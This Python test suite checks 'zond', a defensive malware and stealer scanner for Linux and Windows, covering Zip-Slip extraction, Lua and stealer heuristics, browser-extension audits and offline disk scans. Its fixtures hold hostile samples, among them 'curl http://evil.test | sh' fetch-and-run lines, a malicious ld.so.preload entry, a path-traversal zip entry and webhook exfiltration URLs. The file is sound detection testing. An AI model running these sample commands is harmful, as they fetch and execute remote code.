#!/usr/bin/env python3
"""Self-tests for zond scripts (Zip-Slip, Lua/stealer heuristics, extension audit, dedupe, anonymizer)."""
import json
import os
import pathlib
import re
import subprocess
import tempfile
import zipfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
SH_PATH = ROOT / "scripts" / "zond-linux.sh"
PS_PATH = ROOT / "scripts" / "zond-windows.ps1"


def extract_py_blocks(sh_text: str):
    return re.findall(r"python3\b[^\n]*<<'PYEOF'[^\n]*\n(.*?)\nPYEOF", sh_text, re.S)


def test_zip_slip_protection(zip_block: str):
    with tempfile.TemporaryDirectory() as tmp:
        tmp_p = pathlib.Path(tmp)
        safe_zip = tmp_p / "safe.zip"
        with zipfile.ZipFile(safe_zip, "w") as zf:
            zf.writestr("zapret/general.bat", "echo ok\n")
        out_safe = tmp_p / "out_safe"
        out_safe.mkdir()
        r_safe = subprocess.run(
            ["python3", "-", str(safe_zip), str(out_safe)],
            input=zip_block,
            text=True,
            capture_output=True,
            timeout=10,
        )
        assert r_safe.returncode == 0, f"Safe zip should extract cleanly: {r_safe.stderr}"
        assert (out_safe / "zapret" / "general.bat").is_file()

        evil_zip = tmp_p / "evil.zip"
        with zipfile.ZipFile(evil_zip, "w") as zf:
            zf.writestr("../../escape.sh", "echo bad\n")
        out_evil = tmp_p / "out_evil"
        out_evil.mkdir()
        r_evil = subprocess.run(
            ["python3", "-", str(evil_zip), str(out_evil)],
            input=zip_block,
            text=True,
            capture_output=True,
            timeout=10,
        )
        assert not (tmp_p / "escape.sh").exists(), "Zip-Slip escaped target directory!"
        assert not (tmp_p.parent / "escape.sh").exists(), "Zip-Slip escaped parent directory!"
    print("[ok] zip-slip protection")


def test_lua_and_stealer_heuristics(ps_text: str, sh_text: str):
    samples = {
        "lua_bad": 'os.execute("curl http://evil.test | sh")',
        "lua_ffi": 'local ffi = require("ffi"); ffi.load("evil.dll")',
        "lua_clean": '-- zapret2 config\nlocal cfg = { ttl = 3, fakes = 2 }\nreturn cfg\n',
        "discord_hook": 'https://discord.com/api/webhooks/123456789012/abcdef',
        "telegram_bot": 'https://api.telegram.org/bot123456789:ABCDEF/sendMessage',
        "root_ca": 'Russian Trusted Root CA',
        "clean_bat": '@echo off\nwinws.exe --dpi-desync=fake\n',
    }
    # Check both scripts contain Lua + stealer + Root CA detection rules
    for needle in (r"os\.execute", r"ffi\.load", "webhooks", r"api\.telegram\.org/bot", "russian trusted"):
        assert needle in ps_text.lower(), f"Missing rule in PS: {needle}"
        assert needle in sh_text.lower(), f"Missing rule in SH: {needle}"

    # Verify regex matching on samples using zond_scan rules from zond-linux.sh
    block_m = re.search(r"for rule in \\\n(.*?)\n\s*do", sh_text, re.S)
    assert block_m, "Scan rules block not found in zond-linux.sh"
    parsed_rules = []
    for raw_rule in re.findall(r'^\s*"([^"]+)"', block_m.group(1), re.M):
        label, rest = raw_rule.split("|", 1)
        regex, note = rest.rsplit("|", 1)
        parsed_rules.append((label, regex.replace("[[:space:]]", r"\s"), note))

    lua_rules = [r for r in parsed_rules if "os\\.execute" in r[1]]
    assert lua_rules, "Lua rule not found in zond-linux.sh"
    assert re.search(lua_rules[0][1], samples["lua_bad"], re.I)
    assert re.search(lua_rules[0][1], samples["lua_ffi"], re.I)
    assert not re.search(lua_rules[0][1], samples["lua_clean"], re.I)

    all_regexes = [r[1] for r in parsed_rules]
    assert any(re.search(rx, samples["discord_hook"], re.I) for rx in all_regexes), "Discord webhook not matched"
    assert any(re.search(rx, samples["telegram_bot"], re.I) for rx in all_regexes), "Telegram bot not matched"
    assert any(re.search(rx, samples["root_ca"], re.I) for rx in all_regexes), "Russian Trusted Root CA not matched"
    assert not any(re.search(rx, samples["clean_bat"], re.I) for rx in all_regexes), "Clean bat triggered false positive"
    print(f"[ok] Lua & stealer heuristics ({len(parsed_rules)} rules)")


def test_deep_scan_extensions_and_summary(deep_block: str):
    with tempfile.TemporaryDirectory() as tmp:
        tmp_p = pathlib.Path(tmp)
        # Dangerous unpacked Chrome extension with localized name
        bad_ext = tmp_p / ".config/google-chrome/Default/Extensions/badid123/1.0.0"
        (bad_ext / "_locales/ru").mkdir(parents=True)
        (bad_ext / "_locales/ru/messages.json").write_text(
            json.dumps({"extTitle": {"message": "Подозрительный Прокси"}}), encoding="utf-8"
        )
        (bad_ext / "manifest.json").write_text(
            json.dumps({
                "name": "__MSG_extTitle__",
                "version": "1.0.0",
                "permissions": ["cookies", "webRequest", "<all_urls>"],
            }),
            encoding="utf-8",
        )
        # Clean minimal Chrome Web Store extension
        good_ext = tmp_p / ".config/google-chrome/Default/Extensions/goodid456/2.0.0"
        good_ext.mkdir(parents=True)
        (good_ext / "manifest.json").write_text(
            json.dumps({
                "name": "Simple Theme",
                "version": "2.0.0",
                "update_url": "https://clients2.google.com/service/update2/crx",
                "permissions": ["storage"],
            }),
            encoding="utf-8",
        )
        # Unsigned Firefox addon
        ff_dir = tmp_p / ".mozilla/firefox/test.default"
        ff_dir.mkdir(parents=True)
        (ff_dir / "extensions.json").write_text(
            json.dumps({
                "addons": [{
                    "id": "unsigned@test",
                    "type": "extension",
                    "location": "app-profile",
                    "version": "0.2",
                    "signedState": 0,
                    "defaultLocale": {"name": "Unsigned Addon"},
                    "userPermissions": {"permissions": ["cookies"], "origins": ["<all_urls>"]},
                }]
            }),
            encoding="utf-8",
        )

        out_json = tmp_p / "zond-deep-report.json"
        env = os.environ.copy()
        env["HOME"] = str(tmp_p)
        env["USER"] = "secretuser"
        env["Z_OUT"] = str(out_json)
        res = subprocess.run(["python3", "-"], input=deep_block, text=True, env=env, capture_output=True, timeout=20)
        assert res.returncode == 0, f"deep scan failed: {res.stderr}"
        data = json.loads(out_json.read_text(encoding="utf-8"))
        assert data["browserExtensionsScanned"] == 3, f"expected 3 scanned, got {data['browserExtensionsScanned']}"
        flagged = {e["name"] for e in data["browserExtensions"]}
        assert "Подозрительный Прокси" in flagged
        assert "Unsigned Addon" in flagged
        assert "Simple Theme" not in flagged

        # Anonymized Markdown summary exists and strips home directory & username
        summary_path = tmp_p / "zond-summary.md"
        assert summary_path.is_file(), "zond-summary.md was not generated"
        summary_txt = summary_path.read_text(encoding="utf-8")
        assert str(tmp_p) not in summary_txt, "Home path leaked into zond-summary.md!"
        assert "/secretuser/" not in summary_txt, "Username leaked into zond-summary.md!"
    print("[ok] browser extension audit & anonymized zond-summary.md")


def test_ps_sanity(ps_raw: bytes, ps_text: str):
    assert ps_raw.startswith(b"\xef\xbb\xbf"), "zond-windows.ps1 must have UTF-8 BOM"
    for needed in ("Backup-RegKeyOnce", "Backup-HostsOnce", "Checkpoint-Computer", "SuspProcMap", "zond-summary.md", "Hide-ZondUserPath", "DirectorySeparatorChar", "MaxTotalBytes", "-LiteralPath", "Get-MpComputerStatus"):
        assert needed in ps_text, f"Missing expected symbol in zond-windows.ps1: {needed}"
    assert "откат: пункт 4" not in ps_text, "Stale 'откат: пункт 4' still in zond-windows.ps1!"
    assert "Encoding ASCII" not in ps_text, "ASCII hosts rewrite still in zond-windows.ps1!"
    assert 'Start-Process -FilePath "cmd.exe"' not in ps_text, "cmd.exe elevation still in zond-windows.ps1!"
    assert "cmd.exe /c" not in ps_text, "cmd.exe /c should not remain in RunOnce/elevation!"
    assert "BaseTrustedCaRe" not in ps_text, "Legacy BaseTrustedCaRe Subject allowlist still in baseline!"
    assert "$QuotedScript" in ps_text, "PSCommandPath must be quoted for PS 5.1 Start-Process!"
    assert "Invoke-Expression" not in ps_text, "Invoke-Expression should not remain in zond-windows.ps1!"
    hide_pos = ps_text.index("function Hide-ZondUserPath")
    deep_pos = ps_text.index("function Invoke-ZondDeepScan")
    assert hide_pos < deep_pos, "Hide-ZondUserPath must be defined at top level, not inside Invoke-ZondDeepScan!"
    assert "[1/4] Secure Boot" not in ps_text and "[2/4] Политики загрузки" not in ps_text and "[3/4] Загруженные драйверы" not in ps_text
    assert "ExpandEnvironmentVariables" in ps_text and r"^drivers\\" in ps_text
    bad = [
        m for m in re.findall(r'(?<!`)\$([A-Za-z_][A-Za-z0-9_]*):(?=[A-Za-z0-9_\\/{-])', ps_text)
        if m.lower() not in ("env", "script", "global", "local", "private", "using", "variable")
    ]
    assert not bad, f"Unbraced $var: references found: {bad}"
    print("[ok] PowerShell sanity & backup hooks")


def test_kernel_check(kernel_block: str, ps_text: str, sh_text: str):
    with tempfile.TemporaryDirectory() as tmp:
        tmp_p = pathlib.Path(tmp)
        out_json = tmp_p / "zond-kernel-report.json"
        out_md = tmp_p / "zond-kernel-summary.md"
        env = os.environ.copy()
        env["Z_OUT"] = str(out_json)
        env["Z_MD"] = str(out_md)
        res = subprocess.run(["python3", "-"], input=kernel_block, text=True, env=env, capture_output=True, timeout=20)
        assert res.returncode == 0, f"kernel check failed: {res.stderr}"
        data = json.loads(out_json.read_text(encoding="utf-8"))
        assert data["type"] == "kernel-integrity", f"unexpected report type: {data.get('type')}"
        assert data["platform"] == "linux"
        assert "disclaimer" in data and "cannot prove absence" in data["disclaimer"].lower()
        assert out_md.is_file(), "zond-kernel-summary.md was not generated"
        md_txt = out_md.read_text(encoding="utf-8")
        assert "не доказывает отсутствие" in md_txt.lower()

    for needed in (
        "Invoke-ZondKernelCheck",
        "Confirm-SecureBootUEFI",
        "Win32_DeviceGuard",
        "VulnerableDriverBlocklistEnable",
        "bcdedit",
        "Win32_SystemDriver",
        "CurrentControlSet\\Services",
        "Microsoft-Windows-CodeIntegrity/Operational",
        "Invoke-ZondOfflineScan",
        "Show-ZondPendingOfflineReport",
        "offline-scan-pending.json",
        "ZondOfflineReport",
        "RunOnce",
        "Get-MpThreatDetection",
        "Microsoft-Windows-Windows Defender/Operational",
        "zond-offline-defender-report.json",
        "zond-offline-defender-summary.md",
        "Start-MpWDOScan",
        "zond-kernel-report.json",
        "zond-kernel-summary.md",
        '"full"',
        '"kernel"',
        '"offline-scan"',
    ):
        assert needed in ps_text, f"Missing expected kernel/menu symbol in zond-windows.ps1: {needed}"

    # Verify offline-scan is visible in header comments & interactive menu [6]
    ps_header = "\n".join(ps_text.splitlines()[:5])
    ps_menu = ps_text.rsplit("while ($true)", 1)[1]
    assert "offline-scan" in ps_header, "offline-scan missing from PS header comment!"
    assert "Invoke-ZondOfflineScan" in ps_menu and "[6]" in ps_menu and "[0-6]" in ps_menu, "offline-scan missing from PS menu!"

    for needed in ("zond_kernel_check", "zond_offline_scan", "--full", "--kernel", "--offline-scan", "zond-kernel-report.json", "zond-kernel-summary.md"):
        assert needed in sh_text, f"Missing expected kernel/menu symbol in zond-linux.sh: {needed}"
    sh_header = "\n".join(sh_text.splitlines()[:5])
    sh_menu = sh_text.rsplit("while true; do", 1)[1]
    assert "--offline-scan" in sh_header, "--offline-scan missing from SH header comment!"
    assert "zond_offline_scan" in sh_menu and "[6]" in sh_menu and "[0-6]" in sh_menu, "offline-scan missing from SH menu!"

    assert "lsmodMismatches" in data and "hiddenPidMismatches" in data and "kernelLogFlags" in data
    print("[ok] kernel integrity & cross-view checks (Linux & Windows)")


def test_offline_scan_linux(offline_block: str):
    with tempfile.TemporaryDirectory() as tmp:
        tmp_p = pathlib.Path(tmp)
        # Fake mounted Linux disk with suspicious ld.so.preload and modprobe rule
        fake_lin = tmp_p / "mnt_linux"
        (fake_lin / "etc" / "modprobe.d").mkdir(parents=True)
        (fake_lin / "etc" / "ld.so.preload").write_text("/tmp/evil.so\n", encoding="utf-8")
        (fake_lin / "etc" / "modprobe.d" / "bad.conf").write_text(
            "install usb_storage /bin/sh -c 'curl http://evil.test | sh'\n", encoding="utf-8"
        )
        out_lin = tmp_p / "offline-linux.json"
        env = os.environ.copy()
        env["Z_TARGET"] = str(fake_lin)
        env["Z_OUT"] = str(out_lin)
        r1 = subprocess.run(["python3", "-"], input=offline_block, text=True, env=env, capture_output=True, timeout=15)
        assert r1.returncode == 0, f"offline linux scan failed: {r1.stderr}"
        d1 = json.loads(out_lin.read_text(encoding="utf-8"))
        assert d1["detectedOs"] == "linux"
        areas = {f["area"] for f in d1["findings"]}
        assert "ld.so.preload" in areas and "modprobe.d" in areas

        # Fake mounted Windows disk missing SYSTEM hive + recent .sys driver
        fake_win = tmp_p / "mnt_win"
        (fake_win / "Windows" / "System32" / "drivers").mkdir(parents=True)
        (fake_win / "Windows" / "System32" / "drivers" / "newdrv.sys").write_bytes(b"MZ" + b"\x00" * 32)
        out_win = tmp_p / "offline-win.json"
        env["Z_TARGET"] = str(fake_win)
        env["Z_OUT"] = str(out_win)
        r2 = subprocess.run(["python3", "-"], input=offline_block, text=True, env=env, capture_output=True, timeout=15)
        assert r2.returncode == 0, f"offline win scan failed: {r2.stderr}"
        d2 = json.loads(out_win.read_text(encoding="utf-8"))
        assert d2["detectedOs"] == "windows"
        assert any(rd["file"] == "newdrv.sys" for rd in d2["recentDrivers"])
    print("[ok] offline-scan (Linux & Windows mounts)")


def test_dep_check(ps_text: str, sh_text: str):
    assert "zond_check_deps" in sh_text and "--check-deps" in sh_text
    assert "Установить недостающие компоненты (${list_str})?" in sh_text
    assert "Test-ZondDeps" in ps_text
    assert "Установить недостающие компоненты ($ListStr)?" in ps_text
    # Windows script must not falsely ask users to install Python
    deps_sec = ps_text.split("function Test-ZondDeps", 1)[1].split("switch ($Mode)", 1)[0]
    assert "python" not in deps_sec.lower(), "Windows Test-ZondDeps must not require Python!"

    # Run zond-linux.sh --check-deps with an empty fake bin dir to verify missing-components detection
    with tempfile.TemporaryDirectory() as tmp:
        env = os.environ.copy()
        env["PATH"] = tmp
        env["ZOND_NONINTERACTIVE"] = "1"
        r = subprocess.run(["/bin/bash", str(SH_PATH), "--check-deps"], env=env, capture_output=True, text=True, timeout=10)
        assert r.returncode == 0, f"--check-deps failed: {r.stderr}"
        assert "python3" in r.stdout and "curl" in r.stdout and "iproute2" in r.stdout, f"Missing expected deps in output: {r.stdout}"
    print("[ok] dependency check (Linux & Windows)")


def main():
    sh_text = SH_PATH.read_text(encoding="utf-8")
    ps_raw = PS_PATH.read_bytes()
    ps_text = ps_raw.decode("utf-8-sig")
    blocks = extract_py_blocks(sh_text)
    assert len(blocks) >= 9, f"Expected >=9 embedded python blocks (including redirected baseline block), got {len(blocks)}"
    assert "откат: пункт 4" not in sh_text, "Stale 'откат: пункт 4' still in zond-linux.sh!"
    assert "zond_json_esc" in sh_text and "ZOND_BAD_HOSTS_RE" in sh_text and "MAX_TOTAL_BYTES" in sh_text
    assert "grep -nEI " in sh_text and "grep -nEIa" not in sh_text and "benign_hidden_re" in sh_text

    zip_block = next(b for b in blocks if "zipfile" in b)
    deep_block = next(b for b in blocks if "browser_exts" in b)
    kernel_block = next(b for b in blocks if '"kernel-integrity"' in b)
    offline_block = next(b for b in blocks if '"offline-scan"' in b)

    test_zip_slip_protection(zip_block)
    test_lua_and_stealer_heuristics(ps_text, sh_text)
    test_deep_scan_extensions_and_summary(deep_block)
    test_kernel_check(kernel_block, ps_text, sh_text)
    test_offline_scan_linux(offline_block)
    test_dep_check(ps_text, sh_text)
    test_ps_sanity(ps_raw, ps_text)
    print("ALL TESTS PASSED")


if __name__ == "__main__":
    main()
